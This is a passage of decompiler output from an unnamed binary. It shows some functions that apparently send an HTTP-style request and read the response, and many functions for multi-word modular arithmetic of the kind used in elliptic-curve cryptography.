      FUN_00032800(iVar1);
      FUN_000283a0(iVar1,4,uVar2 & 0xfffff7ff);
    }
    else {
LAB_00011214:
      FUN_000283a0(iVar1,4,uVar2 & 0xfffff7ff);
      if (iVar3 != -1) {
        return iVar1;
      }
    }
    FUN_00032800(iVar1);
    iVar1 = -1;
  }
  return iVar1;
}

// ---------------------------------------------------------
// Function: FUN_0001131c @ 0001131c
// ---------------------------------------------------------

undefined4
FUN_0001131c(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4,
            undefined4 param_5,undefined4 param_6,undefined4 param_7,undefined4 param_8)

{
  undefined4 uVar1;
  undefined4 uVar2;
  undefined4 *puVar3;
  int *piVar4;
  int iVar5;
  int iVar6;
  undefined4 uVar7;
  undefined4 uVar8;
  undefined1 auStack_648 [1528];
  undefined4 local_50;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_2c;
  
  piVar4 = DAT_000114a0;
  puVar3 = DAT_0001149c;
  local_2c = param_3;
  FUN_0002c8a0(DAT_0001149c,0,0x602);
  FUN_0002c8a0(piVar4,0,0x318);
  FUN_00010a00(param_1,puVar3);
  iVar5 = FUN_00010eac(puVar3,piVar4);
  if ((iVar5 == -1) ||
     (iVar5 = FUN_0001116c(piVar4 + 0x81,*(undefined2 *)(puVar3 + 0x140)), iVar5 == -1)) {
    uVar8 = 0;
  }
  else {
    uVar7 = puVar3[2];
    uVar1 = *puVar3;
    uVar2 = puVar3[1];
    local_48 = local_2c;
    local_40 = param_5;
    local_3c = param_6;
    local_38 = param_7;
    uVar8 = 1;
    local_34 = param_8;
    local_50 = 1;
    local_4c = param_2;
    local_44 = param_4;
    thunk_FUN_00036770(auStack_648,puVar3 + 3,0x5f6);
    iVar6 = FUN_00010dac(iVar5,uVar1,uVar2,uVar7);
    if (iVar6 == -1) {
      FUN_00032800(iVar5);
      uVar8 = 0;
    }
    else {
      uVar7 = FUN_00010c5c(iVar5,piVar4);
      if (*piVar4 == 0) {
        FUN_00032800();
        uVar8 = 1;
      }
      else {
        thunk_FUN_00036770(auStack_648,piVar4 + 3,0x30c);
        FUN_00010954(uVar7,*piVar4,piVar4[1],piVar4[2]);
      }
    }
  }
  return uVar8;
}

// ---------------------------------------------------------
// Function: FUN_000114a4 @ 000114a4
// ---------------------------------------------------------

undefined4 FUN_000114a4(undefined4 param_1)

{
  undefined4 uVar1;
  undefined4 uVar2;
  undefined4 *puVar3;
  uint *puVar4;
  int iVar5;
  int iVar6;
  undefined4 uVar7;
  uint uVar8;
  undefined1 auStack_638 [1528];
  undefined4 local_40;
  undefined4 local_3c;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  undefined4 local_28;
  undefined4 local_24;
  
  puVar4 = DAT_00011618;
  puVar3 = DAT_00011614;
  FUN_0002c8a0(DAT_00011614,0,0x602);
  FUN_0002c8a0(puVar4,0,0x318);
  FUN_00010a00(param_1,puVar3);
  iVar5 = FUN_00010eac(puVar3,puVar4);
  if ((iVar5 != -1) &&
     (iVar5 = FUN_0001116c(puVar4 + 0x81,*(undefined2 *)(puVar3 + 0x140)), iVar5 != -1)) {
    uVar7 = *puVar3;
    uVar1 = puVar3[1];
    uVar2 = puVar3[2];
    local_40 = 0;
    local_3c = 0;
    local_38 = 0;
    local_34 = 0;
    local_30 = 0;
    local_2c = 0;
    local_28 = 0;
    local_24 = 0;
    thunk_FUN_00036770(auStack_638,puVar3 + 3,0x5f6);
    iVar6 = FUN_00010dac(iVar5,uVar7,uVar1,uVar2);
    if (iVar6 == -1) {
      FUN_00032800(iVar5);
    }
    else {
      uVar7 = FUN_00010c5c(iVar5,puVar4);
      if (puVar4[0xc5] == 200) {
        uVar8 = 0;
        do {
          iVar5 = FUN_000329b0(uVar7,DAT_0001161c,0x10);
          uVar8 = uVar8 + iVar5;
          if ((iVar5 < 1) || (*puVar4 <= uVar8)) break;
        } while (uVar8 < 0x10);
        FUN_00032800(uVar7);
      }
      else {
        FUN_00032800();
      }
    }
  }
  return DAT_0001161c;
}

// ---------------------------------------------------------
// Function: FUN_00011620 @ 00011620
// ---------------------------------------------------------

undefined4 FUN_00011620(undefined4 param_1,int param_2)

{
  undefined4 uVar1;
  undefined4 uVar2;
  undefined4 uVar3;
  undefined4 *puVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  undefined1 auStack_930 [1528];
  undefined4 local_338;
  undefined4 local_334;
  undefined4 local_330;
  undefined4 local_32c;
  undefined4 local_328;
  undefined4 local_324;
  undefined4 local_320;
  undefined4 local_31c;
  
  iVar7 = DAT_000117fc;
  puVar4 = DAT_000117f8;
  FUN_0002c8a0(DAT_000117f8,0,0x602);
  FUN_0002c8a0(iVar7,0,0x318);
  FUN_00010a00(param_1,puVar4);
  if (param_2 != 0) {
    FUN_0002cb54((int)puVar4 + 0x502,param_2);
  }
  iVar5 = FUN_00010eac(puVar4,iVar7);
  if ((iVar5 != -1) &&
     (iVar5 = FUN_0001116c(iVar7 + 0x204,*(undefined2 *)(puVar4 + 0x140)), iVar5 != -1)) {
    uVar1 = *puVar4;
    uVar2 = puVar4[1];
    uVar3 = puVar4[2];
    local_338 = 0;
    local_334 = 0;
    local_330 = 0;
    local_32c = 0;
    local_328 = 0;
    local_324 = 0;
    local_320 = 0;
    local_31c = 0;
    thunk_FUN_00036770(auStack_930,puVar4 + 3,0x5f6);
    iVar6 = FUN_00010dac(iVar5,uVar1,uVar2,uVar3);
    if ((iVar6 != -1) && (iVar5 = FUN_00010c5c(iVar5,iVar7), *(int *)(iVar7 + 0x314) == 200)) {
      thunk_FUN_00036770(&local_338,iVar7,0x318);
      uVar2 = *puVar4;
      uVar3 = puVar4[1];
      uVar1 = puVar4[2];
      thunk_FUN_00036770(auStack_930,puVar4 + 3,0x5f6);
      iVar7 = FUN_00010ba4(iVar5,uVar2,uVar3,uVar1);
      iVar6 = FUN_000109d8((int)puVar4 + 0x502);
      if (iVar7 == iVar6) {
        FUN_00032800(iVar5);
        return 1;
      }
      FUN_00029920((int)puVar4 + 0x502);
    }
    FUN_00032800(iVar5);
  }
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_00011800 @ 00011800
// ---------------------------------------------------------

void FUN_00011800(undefined4 *param_1)

{
  int iVar1;
  undefined4 *puVar2;
  
  *param_1 = 0;
  param_1[1] = 0;
  iVar1 = 8;
  do {
    puVar2 = (undefined4 *)((int)param_1 + iVar1);
    iVar1 = iVar1 + 8;
    *puVar2 = 0;
    puVar2[1] = 0;
  } while (iVar1 != 0x30);
  return;
}

// ---------------------------------------------------------
// Function: FUN_00011838 @ 00011838
// ---------------------------------------------------------

undefined4 FUN_00011838(int param_1)

{
  int *piVar1;
  int iVar2;
  int iVar3;
  
  iVar3 = 0;
  do {
    iVar2 = param_1 + iVar3;
    piVar1 = (int *)(param_1 + iVar3);
    iVar3 = iVar3 + 8;
    if (*piVar1 != 0 || *(int *)(iVar2 + 4) != 0) {
      return 0;
    }
  } while (iVar3 != 0x30);
  return 1;
}

// ---------------------------------------------------------
// Function: FUN_0001186c @ 0001186c
// ---------------------------------------------------------

undefined8 FUN_0001186c(int param_1,uint param_2)

{
  uint uVar1;
  uint *puVar2;
  uint uVar3;
  
  uVar1 = param_2 & 0x3f;
  puVar2 = (uint *)((param_2 >> 6) * 8 + param_1);
  uVar3 = 1 >> (0x20 - uVar1 & 0xff);
  if (-1 < (int)(uVar1 - 0x20)) {
    uVar3 = 1 << (uVar1 - 0x20 & 0xff);
  }
  return CONCAT44(uVar3 & puVar2[1],1 << uVar1 & *puVar2);
}

// ---------------------------------------------------------
// Function: FUN_000118b0 @ 000118b0
// ---------------------------------------------------------

int FUN_000118b0(int param_1)

{
  byte bVar1;
  uint uVar2;
  uint uVar3;
  int iVar4;
  int iVar5;
  bool bVar6;
  
  iVar5 = 5;
  do {
    if (*(int *)(param_1 + iVar5 * 8) != 0 || *(int *)(param_1 + iVar5 * 8 + 4) != 0) {
      iVar5 = iVar5 + 1;
      if (iVar5 == 0) {
        return 0;
      }
      param_1 = iVar5 * 8 + param_1;
      uVar3 = *(uint *)(param_1 + -4);
      uVar2 = *(uint *)(param_1 + -8);
      if (uVar2 == 0 && uVar3 == 0) {
        iVar4 = 0;
      }
      else {
        iVar4 = 0;
        do {
          bVar1 = (byte)uVar3;
          uVar3 = uVar3 >> 1;
          uVar2 = (uint)(bVar1 & 1) << 0x1f | uVar2 >> 1;
          iVar4 = iVar4 + 1;
        } while (uVar2 != 0 || uVar3 != 0);
      }
      return iVar5 * 0x40 + -0x40 + iVar4;
    }
    bVar6 = iVar5 != 0;
    iVar5 = iVar5 + -1;
  } while (bVar6);
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_00011930 @ 00011930
// ---------------------------------------------------------

void FUN_00011930(undefined4 *param_1,undefined4 *param_2)

{
  undefined4 *puVar1;
  undefined4 *puVar2;
  undefined4 uVar3;
  int iVar4;
  
  uVar3 = param_2[1];
  *param_1 = *param_2;
  param_1[1] = uVar3;
  iVar4 = 8;
  do {
    puVar2 = (undefined4 *)((int)param_2 + iVar4);
    puVar1 = (undefined4 *)((int)param_1 + iVar4);
    uVar3 = puVar2[1];
    iVar4 = iVar4 + 8;
    *puVar1 = *puVar2;
    puVar1[1] = uVar3;
  } while (iVar4 != 0x30);
  return;
}

// ---------------------------------------------------------
// Function: FUN_0001196c @ 0001196c
// ---------------------------------------------------------

undefined4 FUN_0001196c(int param_1,int param_2)

{
  uint uVar1;
  uint uVar2;
  uint *puVar3;
  uint uVar4;
  uint *puVar5;
  uint uVar6;
  int iVar7;
  
  iVar7 = 5;
  while( true ) {
    puVar3 = (uint *)(param_2 + iVar7 * 8);
    puVar5 = (uint *)(param_1 + iVar7 * 8);
    uVar1 = *puVar5;
    uVar2 = puVar5[1];
    uVar4 = *puVar3;
    uVar6 = puVar3[1];
    if ((uVar6 <= uVar2 && uVar2 != uVar6) || ((uVar2 == uVar6 && (uVar4 < uVar1)))) {
      return 1;
    }
    iVar7 = iVar7 + -1;
    if ((uVar2 <= uVar6 && uVar6 != uVar2) || ((uVar6 == uVar2 && (uVar1 < uVar4)))) break;
    if (iVar7 == -1) {
      return 0;
    }
  }
  return 0xffffffff;
}

// ---------------------------------------------------------
// Function: FUN_000119e0 @ 000119e0
// ---------------------------------------------------------

undefined8 FUN_000119e0(int param_1,int param_2,uint param_3)

{
  uint *puVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  int iVar10;
  
  uVar9 = -param_3 + 0x40;
  uVar6 = 0;
  uVar7 = 0;
  iVar10 = 0;
  uVar8 = -param_3 + 0x20;
  do {
    uVar2 = *(uint *)(iVar10 + param_2);
    uVar3 = ((uint *)(iVar10 + param_2))[1];
    uVar4 = uVar3 << (param_3 & 0xff) | uVar2 >> (0x20 - param_3 & 0xff);
    puVar1 = (uint *)(param_1 + iVar10);
    if (-1 < (int)(param_3 - 0x20)) {
      uVar4 = uVar2 << (param_3 - 0x20 & 0xff);
    }
    uVar5 = uVar6 | uVar2 << (param_3 & 0xff);
    iVar10 = iVar10 + 8;
    uVar4 = uVar7 | uVar4;
    uVar6 = uVar2 >> (uVar9 & 0xff) | uVar3 << (0x20 - uVar9 & 0xff);
    if (-1 < (int)uVar8) {
      uVar6 = uVar3 >> (uVar8 & 0xff);
    }
    uVar7 = uVar3 >> (uVar9 & 0xff);
    *puVar1 = uVar5;
    puVar1[1] = uVar4;
  } while (iVar10 != 0x30);
  return CONCAT44(uVar7,uVar6);
}

// ---------------------------------------------------------
// Function: FUN_00011a88 @ 00011a88
// ---------------------------------------------------------

void FUN_00011a88(int param_1)

{
  uint uVar1;
  uint uVar2;
  int iVar3;
  
  uVar2 = 0;
  iVar3 = param_1 + -0x30;
  do {
    uVar1 = *(uint *)(param_1 + 0x28);
    *(uint *)(param_1 + 0x28) = (uint)((byte)*(uint *)(param_1 + 0x2c) & 1) << 0x1f | uVar1 >> 1;
    *(uint *)(param_1 + 0x2c) = uVar2 | *(uint *)(param_1 + 0x2c) >> 1;
    param_1 = param_1 + -8;
    uVar2 = uVar1 << 0x1f;
  } while (param_1 != iVar3);
  return;
}

// ---------------------------------------------------------
// Function: FUN_00011ad4 @ 00011ad4
// ---------------------------------------------------------

uint FUN_00011ad4(int param_1,int param_2,int param_3)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  int iVar7;
  uint *puVar8;
  
  iVar7 = 0;
  uVar6 = 0;
  do {
    uVar1 = *(uint *)(iVar7 + param_2);
    uVar2 = ((uint *)(iVar7 + param_2))[1];
    uVar3 = *(uint *)(param_3 + iVar7);
    uVar4 = uVar3 + uVar1;
    uVar5 = uVar4 + uVar6;
    uVar3 = ((uint *)(param_3 + iVar7))[1] + uVar2 + (uint)CARRY4(uVar3,uVar1) +
            (uint)CARRY4(uVar4,uVar6);
    puVar8 = (uint *)(param_1 + iVar7);
    iVar7 = iVar7 + 8;
    if ((uVar1 == uVar5) && (uVar2 == uVar3)) {
LAB_00011af8:
      *puVar8 = uVar5;
      puVar8[1] = uVar3;
    }
    else {
      uVar6 = 0;
      if ((uVar2 <= uVar3) && ((uVar2 != uVar3 || (uVar1 <= uVar5)))) goto LAB_00011af8;
      uVar6 = 1;
      *puVar8 = uVar5;
      puVar8[1] = uVar3;
    }
    if (iVar7 == 0x30) {
      return uVar6;
    }
  } while( true );
}

// ---------------------------------------------------------
// Function: FUN_00011b88 @ 00011b88
// ---------------------------------------------------------

uint FUN_00011b88(int param_1,int param_2,int param_3)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  int iVar7;
  uint *puVar8;
  
  iVar7 = 0;
  uVar6 = 0;
  do {
    uVar4 = *(uint *)(iVar7 + param_2);
    uVar5 = ((uint *)(iVar7 + param_2))[1];
    uVar1 = *(uint *)(param_3 + iVar7);
    uVar2 = uVar4 - uVar1;
    uVar3 = uVar2 - uVar6;
    uVar1 = (uVar5 - (((uint *)(param_3 + iVar7))[1] + (uint)(uVar4 < uVar1))) -
            (uint)(uVar2 < uVar6);
    puVar8 = (uint *)(param_1 + iVar7);
    iVar7 = iVar7 + 8;
    if ((uVar4 == uVar3) && (uVar5 == uVar1)) {
LAB_00011bac:
      *puVar8 = uVar3;
      puVar8[1] = uVar1;
    }
    else {
      uVar6 = 0;
      if ((uVar1 <= uVar5) && ((uVar1 != uVar5 || (uVar3 <= uVar4)))) goto LAB_00011bac;
      uVar6 = 1;
      *puVar8 = uVar3;
      puVar8[1] = uVar1;
    }
    if (iVar7 == 0x30) {
      return uVar6;
    }
  } while( true );
}

// ---------------------------------------------------------
// Function: FUN_00011c3c @ 00011c3c
// ---------------------------------------------------------

void FUN_00011c3c(undefined4 *param_1,undefined4 param_2,uint param_3,uint param_4,uint param_5,
                 uint param_6)

{
  longlong lVar1;
  longlong lVar2;
  uint uVar3;
  uint uVar4;
  uint local_38;
  uint local_34;
  int local_2c;
  
  lVar1 = (ulonglong)param_3 * (ulonglong)param_6;
  lVar2 = (ulonglong)param_4 * (ulonglong)param_6;
  local_34 = (uint)((ulonglong)lVar1 >> 0x20);
  local_38 = (uint)lVar1;
  lVar1 = lVar1 + (ulonglong)param_4 * (ulonglong)param_5 +
          ((ulonglong)param_3 * (ulonglong)param_5 >> 0x20);
  uVar3 = (uint)lVar1;
  local_2c = (int)((ulonglong)lVar2 >> 0x20);
  uVar4 = (uint)((ulonglong)lVar1 >> 0x20);
  if ((uVar4 <= local_34 && local_34 != uVar4) || ((local_34 == uVar4 && (uVar3 < local_38)))) {
    lVar2 = CONCAT44(local_2c + 1,(int)lVar2);
  }
  *(ulonglong *)(param_1 + 2) = lVar2 + (ulonglong)uVar4;
  *param_1 = (int)((ulonglong)param_3 * (ulonglong)param_5);
  param_1[1] = uVar3;
  return;
}

// ---------------------------------------------------------
// Function: FUN_00011dc0 @ 00011dc0
// ---------------------------------------------------------

void FUN_00011dc0(uint *param_1,undefined4 param_2,uint param_3,uint param_4,uint param_5,
                 int param_6,uint param_7,int param_8,uint param_9,int param_10)

{
  uint uVar1;
  uint uVar2;
  
  uVar2 = param_8 + param_4 + (uint)CARRY4(param_7,param_3);
  uVar1 = 0;
  if ((uVar2 <= param_4 && param_4 != uVar2) ||
     ((param_4 == uVar2 && (param_7 + param_3 < param_3)))) {
    uVar1 = 1;
  }
  param_1[2] = param_9 + param_5 + uVar1;
  param_1[3] = param_10 + param_6 + (uint)CARRY4(param_9,param_5) +
               (uint)CARRY4(param_9 + param_5,uVar1);
  *param_1 = param_7 + param_3;
  param_1[1] = uVar2;
  return;
}

// ---------------------------------------------------------
// Function: FUN_00011e48 @ 00011e48
// ---------------------------------------------------------

/* WARNING: Restarted to delay deadcode elimination for space: stack */

void FUN_00011e48(int param_1,int param_2,int param_3)

{
  int iVar1;
  uint uVar2;
  uint *puVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  undefined4 *puVar8;
  undefined4 *puVar9;
  uint uVar10;
  bool bVar11;
  bool bVar12;
  uint local_60;
  uint local_5c;
  uint local_54;
  uint local_50;
  uint local_4c;
  undefined4 local_48;
  undefined4 uStack_44;
  uint local_40;
  uint local_3c;
  uint local_38;
  uint local_34;
  uint local_30;
  uint local_2c;
  
  local_50 = 0;
  local_4c = 0;
  uVar10 = 0;
  uVar4 = 0;
  uVar6 = 0;
  do {
    if (uVar10 < 6) {
      local_54 = 0;
LAB_00011e80:
      puVar8 = (undefined4 *)(local_54 * 8 + param_2);
      uVar2 = 0;
      puVar9 = (undefined4 *)((uVar10 - local_54) * 8 + param_3);
      local_60 = 0;
      local_5c = 0;
      do {
        local_54 = local_54 + 1;
        FUN_00011c3c(&local_48,uVar2,*puVar8,puVar8[1],*puVar9,puVar9[1]);
        local_38 = local_50;
        local_34 = local_4c;
        local_30 = uVar4;
        local_2c = uVar6;
        FUN_00011dc0(&local_38,&local_38,local_50,local_4c,uVar4,uVar6,local_48,uStack_44,local_40,
                     local_3c);
        local_50 = local_38;
        local_4c = local_34;
        puVar8 = puVar8 + 2;
        puVar9 = puVar9 + -2;
        uVar2 = 0;
        if (local_2c < local_3c) {
          uVar2 = 1;
        }
        else if (local_3c == local_2c) {
          uVar2 = (uint)(local_30 < local_40);
        }
        bVar11 = CARRY4(local_60,uVar2);
        local_60 = local_60 + uVar2;
        local_5c = local_5c + bVar11;
        bVar12 = uVar10 <= local_54;
        bVar11 = local_54 == uVar10;
        if (!bVar12 || bVar11) {
          bVar12 = 4 < local_54;
          bVar11 = local_54 == 5;
        }
        uVar5 = local_30;
        uVar4 = local_30;
        uVar7 = local_2c;
        uVar6 = local_2c;
      } while (!bVar12 || bVar11);
    }
    else {
      local_54 = uVar10 - 5;
      if (local_54 < 6 && local_54 <= uVar10) goto LAB_00011e80;
      local_60 = 0;
      local_5c = 0;
      uVar5 = uVar4;
      uVar7 = uVar6;
    }
    iVar1 = uVar10 * 8;
    uVar10 = uVar10 + 1;
    puVar3 = (uint *)(param_1 + iVar1);
    *puVar3 = local_50;
    puVar3[1] = local_4c;
    uVar4 = local_60;
    uVar6 = local_5c;
    local_50 = uVar5;
    local_4c = uVar7;
    if (uVar10 == 0xb) {
      *(uint *)(param_1 + 0x58) = uVar5;
      *(uint *)(param_1 + 0x5c) = uVar7;
      return;
    }
  } while( true );
}

// ---------------------------------------------------------
// Function: FUN_00012030 @ 00012030
// ---------------------------------------------------------

void FUN_00012030(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  longlong lVar2;
  
  lVar2 = FUN_00011ad4();
  if ((lVar2 == 0) && (iVar1 = FUN_0001196c(param_1,param_4), iVar1 < 0)) {
    return;
  }
  FUN_00011b88(param_1,param_1,param_4);
  return;
}

// ---------------------------------------------------------
// Function: FUN_00012084 @ 00012084
// ---------------------------------------------------------

void FUN_00012084(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  longlong lVar1;
  
  lVar1 = FUN_00011b88();
  if (lVar1 == 0) {
    return;
  }
  FUN_00011ad4(param_1,param_1,param_4);
  return;
}

// ---------------------------------------------------------
// Function: FUN_000120c4 @ 000120c4
// ---------------------------------------------------------

void FUN_000120c4(undefined4 param_1,int param_2)

{
  int iVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  int iVar8;
  uint *puVar9;
  longlong lVar10;
  longlong lVar11;
  undefined8 uVar12;
  uint local_b8 [2];
  undefined1 auStack_b0 [8];
  undefined1 auStack_a8 [32];
  uint local_88;
  uint local_84;
  undefined8 local_80;
  undefined8 local_78;
  undefined1 auStack_58 [52];
  
  iVar8 = param_2 + 0x30;
  while( true ) {
    iVar1 = FUN_00011838(iVar8);
    if (iVar1 != 0) break;
    FUN_00011800(local_b8);
    FUN_00011800(&local_88);
    FUN_00011930(local_b8,iVar8);
    lVar10 = FUN_000119e0(auStack_58,iVar8,0x20);
    lVar11 = FUN_00011ad4(auStack_b0,auStack_b0,auStack_58);
    local_80 = lVar10 + lVar11;
    uVar12 = FUN_00011ad4(auStack_a8,auStack_a8,iVar8);
    local_78 = uVar12;
    uVar12 = FUN_00011b88(local_b8,local_b8,auStack_58);
    uVar7 = (uint)local_80;
    uVar5 = local_88 - (uint)uVar12;
    uVar6 = uVar5 - (uint)lVar10;
    uVar5 = (local_84 - ((int)((ulonglong)uVar12 >> 0x20) + (uint)(local_88 < (uint)uVar12))) -
            ((int)((ulonglong)lVar10 >> 0x20) + (uint)(uVar5 < (uint)lVar10));
    if ((local_84 <= uVar5 && uVar5 != local_84) || ((uVar5 == local_84 && (local_88 < uVar6)))) {
      local_80 = local_80 + -1;
      uVar2 = (uint)((ulonglong)local_80 >> 0x20);
      puVar9 = local_b8;
      while ((uVar7 == 0 && (uVar2 == 0xffffffff))) {
        uVar7 = puVar9[0x10];
        uVar2 = (puVar9[0x11] - 1) + (uint)(uVar7 != 0);
        puVar9[0x10] = uVar7 - 1;
        puVar9[0x11] = uVar2;
        puVar9 = puVar9 + 2;
      }
    }
    local_88 = uVar6;
    local_84 = uVar5;
    FUN_00011800(iVar8);
    uVar7 = 0;
    iVar1 = 0;
    do {
      puVar9 = (uint *)(param_2 + iVar1);
      uVar5 = *puVar9;
      uVar6 = puVar9[1];
      uVar2 = *(uint *)((int)local_b8 + iVar1);
      uVar3 = uVar2 + uVar5;
      uVar4 = uVar3 + uVar7;
      uVar2 = *(int *)(auStack_b0 + iVar1 + -4) + uVar6 + (uint)CARRY4(uVar2,uVar5) +
              (uint)CARRY4(uVar3,uVar7);
      iVar1 = iVar1 + 8;
      if ((uVar5 != uVar4) || (uVar6 != uVar2)) {
        uVar7 = 0;
        if (uVar2 < uVar6) {
          uVar7 = 1;
        }
        else if (uVar6 == uVar2) {
          uVar7 = (uint)(uVar4 < uVar5);
        }
      }
      *puVar9 = uVar4;
      puVar9[1] = uVar2;
    } while (iVar1 != 0x48);
  }
  while( true ) {
    iVar8 = FUN_0001196c(param_2,DAT_000122d8);
    if (iVar8 < 1) break;
    FUN_00011b88(param_2,param_2,DAT_000122d8);
  }
  FUN_00011930(param_1);
  return;
}

// ---------------------------------------------------------
// Function: FUN_000122dc @ 000122dc
// ---------------------------------------------------------

void FUN_000122dc(undefined4 param_1)

{
  undefined1 auStack_70 [100];
  
  FUN_00011e48(auStack_70);
  FUN_000120c4(param_1,auStack_70);
  return;
}

// ---------------------------------------------------------
// Function: FUN_0001230c @ 0001230c
// ---------------------------------------------------------

/* WARNING: Restarted to delay deadcode elimination for space: stack */

void FUN_0001230c(undefined4 param_1,int param_2)

{
  undefined4 *puVar1;
  undefined4 *puVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  bool bVar9;
  bool bVar10;
  uint local_c0;
  uint local_bc;
  uint local_b8;
  uint local_b4;
  uint local_b0;
  uint local_ac;
  uint auStack_a8 [22];
  uint local_50;
  uint local_4c;
  uint local_48;
  uint local_44;
  uint local_40;
  uint local_3c;
  uint local_38;
  uint local_34;
  uint local_30;
  uint local_2c;
  
  local_b8 = 0;
  local_b4 = 0;
  local_c0 = 0;
  local_bc = 0;
  uVar5 = 0;
LAB_00012340:
  local_b0 = 0;
  local_ac = 0;
  uVar6 = 0;
  uVar8 = uVar5;
  while( true ) {
    puVar1 = (undefined4 *)(uVar5 * 8 + param_2);
    puVar2 = (undefined4 *)(param_2 + uVar6 * 8);
    FUN_00011c3c(&local_48,puVar2,*puVar2,puVar2[1],*puVar1,puVar1[1]);
    bVar9 = uVar6 < uVar5;
    uVar6 = uVar6 + 1;
    uVar5 = uVar8 - uVar6;
    uVar3 = local_40;
    uVar4 = local_3c;
    if (bVar9) {
      bVar9 = CARRY4(local_48,local_48);
      local_48 = local_48 * 2;
      uVar4 = local_3c * 2 + (uint)CARRY4(local_40,local_40);
      bVar10 = CARRY4(local_b0,-((int)local_3c >> 0x1f));
      local_b0 = local_b0 + -((int)local_3c >> 0x1f);
      local_ac = local_ac + bVar10;
      uVar3 = local_40 * 2 | local_44 >> 0x1f;
      local_44 = local_44 * 2 + (uint)bVar9;
    }
    local_30 = local_b8;
    local_2c = local_b4;
    local_38 = local_c0;
    local_34 = local_bc;
    local_40 = uVar3;
    local_3c = uVar4;
    FUN_00011dc0(&local_38,local_b4,local_c0,local_bc,local_b8,local_b4,local_48,local_44,uVar3,
                 uVar4);
    local_b8 = local_30;
    local_b4 = local_2c;
    local_c0 = local_38;
    local_bc = local_34;
    uVar7 = uVar8;
    if ((uVar4 <= local_2c) && ((uVar4 != local_2c || (uVar3 <= local_30)))) break;
    bVar9 = 0xfffffffe < local_b0;
    local_b0 = local_b0 + 1;
    local_ac = local_ac + bVar9;
    if (uVar8 < uVar6) goto LAB_000124fc;
LAB_0001239c:
    if (uVar5 < uVar6) {
LAB_000124fc:
      while( true ) {
        uVar8 = uVar7 + 1;
        uVar6 = local_b8;
        uVar3 = local_b4;
        auStack_a8[uVar7 * 2] = local_c0;
        auStack_a8[uVar7 * 2 + 1] = local_bc;
        if (uVar8 == 0xb) {
          local_50 = local_b8;
          local_4c = local_b4;
          FUN_000120c4(param_1,auStack_a8);
          return;
        }
        local_b8 = local_b0;
        local_b4 = local_ac;
        uVar5 = uVar8;
        local_c0 = uVar6;
        local_bc = uVar3;
        if (uVar8 < 6) goto LAB_00012340;
        uVar6 = uVar7 - 4;
        if ((uVar6 <= uVar8) && (uVar5 = uVar8 - uVar6, uVar6 <= uVar5)) break;
        local_b0 = 0;
        local_ac = 0;
        uVar7 = uVar8;
      }
      local_b0 = 0;
      local_ac = 0;
    }
  }
  if (uVar6 <= uVar8) goto LAB_0001239c;
  goto LAB_000124fc;
}

// ---------------------------------------------------------
// Function: FUN_000125e0 @ 000125e0
// ---------------------------------------------------------

void FUN_000125e0(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  int iVar1;
  longlong lVar2;
  uint local_e8 [11];
  uint local_bc;
  uint local_b8;
  undefined4 local_b4;
  uint local_8c;
  uint local_88 [12];
  uint local_58 [13];
  
  iVar1 = FUN_00011838(param_2);
  if (iVar1 == 0) {
    FUN_00011930(local_58,param_2);
    FUN_00011930(local_88,param_3);
    FUN_00011800(&local_b8);
    local_b8 = 1;
    local_b4 = 0;
    FUN_00011800(local_e8);
LAB_00012660:
    iVar1 = FUN_0001196c(local_58,local_88);
    if (iVar1 != 0) {
      while ((local_58[0] & 1) == 0) {
        FUN_00011a88(local_58);
joined_r0x00012758:
        if ((local_b8 & 1) == 0) {
          FUN_00011a88(&local_b8);
          goto LAB_00012660;
        }
        lVar2 = FUN_00011ad4(&local_b8,&local_b8,param_3);
        FUN_00011a88(&local_b8);
        if (lVar2 == 0) goto LAB_00012660;
        local_8c = local_8c | 0x80000000;
        iVar1 = FUN_0001196c(local_58,local_88);
        if (iVar1 == 0) goto LAB_00012738;
      }
      if ((local_88[0] & 1) == 0) {
        FUN_00011a88(local_88);
      }
      else {
        if (0 < iVar1) {
          FUN_00011b88(local_58,local_58,local_88);
          FUN_00011a88(local_58);
          iVar1 = FUN_0001196c(&local_b8,local_e8);
          if (iVar1 < 0) {
            FUN_00011ad4(&local_b8,&local_b8,param_3);
          }
          FUN_00011b88(&local_b8,&local_b8,local_e8);
          goto joined_r0x00012758;
        }
        FUN_00011b88(local_88,local_88,local_58);
        FUN_00011a88(local_88);
        iVar1 = FUN_0001196c(local_e8,&local_b8);
        if (iVar1 < 0) {
          FUN_00011ad4(local_e8,local_e8,param_3);
        }
        FUN_00011b88(local_e8,local_e8,&local_b8);
      }
      if ((local_e8[0] & 1) == 0) {
        FUN_00011a88(local_e8);
      }
      else {
        lVar2 = FUN_00011ad4(local_e8,local_e8,param_3);
        FUN_00011a88(local_e8);
        if (lVar2 != 0) {
          local_bc = local_bc | 0x80000000;
        }
      }
      goto LAB_00012660;
    }
LAB_00012738:
    FUN_00011930(param_1,&local_b8);
  }
  else {
    FUN_00011800(param_1);
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_00012844 @ 00012844
// ---------------------------------------------------------

void FUN_00012844(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined1 auStack_48 [52];
  
  FUN_0001230c(auStack_48,param_3);
  FUN_000122dc(param_1,param_1,auStack_48);
  FUN_000122dc(auStack_48,auStack_48,param_3);
  FUN_000122dc(param_2,param_2,auStack_48);
  return;
}

// ---------------------------------------------------------
